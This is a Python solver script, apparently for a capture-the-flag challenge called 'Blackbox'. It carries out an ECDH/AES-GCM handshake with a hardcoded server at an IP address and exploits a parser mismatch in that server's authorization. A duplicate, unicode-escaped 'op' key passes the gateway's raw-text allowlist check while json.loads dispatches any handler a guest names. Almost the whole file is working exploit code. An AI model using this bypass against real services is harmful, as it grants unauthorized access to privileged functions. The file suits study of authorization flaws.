#!/usr/bin/env python3
"""Blackbox (challenge 73) solver.

Protocol:
  POST /api/session -> guest_token
  POST /api/transport/handshake {guest_token, client_pub} -> server_pub,salt,sid  (ECDH P-256 + HKDF)
  POST /api/gateway  {sid,seq,iv,ct,tag}  AES-256-GCM, AAD=canonical {"seq":n,"sid":sid,"v":1}
  plaintext canonical {"op":..,"args":..}

Vulnerability:
  The gateway authorizes the op by regex-scanning the RAW plaintext for the FIRST
  `"op":"<value>"` occurrence and checking it against the guest allowlist
  {status, search, ping}.  Dispatch then parses the plaintext with json.loads
  (duplicate key last-wins, unicode escapes decoded).  Sending a plaintext like
  {"op":"status","op":"<handler>","args":{...}} passes the raw scan (sees
  "op":"status") while json.loads yields op=<handler>.  This lets a guest
  dispatch any real handler name.

Usage:
  python3 -I solve.py [handler_name] [json_args]
"""
import base64, json, os, sys, time, urllib.request, urllib.error
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives import serialization, hashes
from cryptography.hazmat.primitives.kdf.hkdf import HKDF
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

BASE = "http://20.207.193.56:8080"
INFO = b"blackbox:gw:v1"


def b64e(b): return base64.b64encode(b).decode()
def b64d(s): return base64.b64decode(s)


def post(path, obj):
    data = json.dumps(obj).encode()
    req = urllib.request.Request(BASE + path, data=data, method="POST",
                                 headers={"content-type": "application/json"})
    try:
        with urllib.request.urlopen(req, timeout=25) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def cj(o):
    def enc(v):
        if isinstance(v, dict):
            return "{" + ",".join(json.dumps(k) + ":" + enc(v[k]) for k in sorted(v)) + "}"
        return json.dumps(v, separators=(",", ":"))
    return enc(o).encode()


class GW:
    def __init__(self):
        st, b = post("/api/session", {})
        self.tok = json.loads(b)["guest_token"]
        priv = ec.generate_private_key(ec.SECP256R1())
        pub = priv.public_key().public_bytes(serialization.Encoding.X962,
                                             serialization.PublicFormat.UncompressedPoint)
        st, b = post("/api/transport/handshake", {"guest_token": self.tok, "client_pub": b64e(pub)})
        j = json.loads(b)
        sp = ec.EllipticCurvePublicKey.from_encoded_point(ec.SECP256R1(), b64d(j["server_pub"]))
        shared = priv.exchange(ec.ECDH(), sp)
        key = HKDF(algorithm=hashes.SHA256(), length=32, salt=b64d(j["salt"]), info=INFO).derive(shared)
        self.aes = AESGCM(key)
        self.sid = j["sid"]
        self.seq = 0

    def aad(self, seq): return cj({"seq": seq, "sid": self.sid, "v": 1})

    def raw(self, pt_bytes):
        self.seq += 1
        iv = os.urandom(12)
        out = self.aes.encrypt(iv, pt_bytes, self.aad(self.seq))
        env = {"sid": self.sid, "seq": self.seq, "iv": b64e(iv),
               "ct": b64e(out[:-16]), "tag": b64e(out[-16:])}
        st, b = post("/api/gateway", env)
        if st != 200:
            return st, b.decode(errors="replace")
        j = json.loads(b)
        buf = b64d(j["ct"]) + b64d(j["tag"])
        pt2 = self.aes.decrypt(b64d(j["iv"]), buf, self.aad(j["seq"]))
        return st, pt2.decode()

    def bypass(self, handler, args):
        """Smuggle handler past the raw-text op scan."""
        pt = ('{"op":"status","\\u006fp":' + json.dumps(handler) +
              ',"args":' + json.dumps(args or {}) + '}').encode()
        return self.raw(pt)


def main():
    handler = sys.argv[1] if len(sys.argv) > 1 else "status"
    args = json.loads(sys.argv[2]) if len(sys.argv) > 2 else {}
    g = GW()
    st, body = g.bypass(handler, args)
    print(st, body[:2000])


if __name__ == "__main__":
    main()
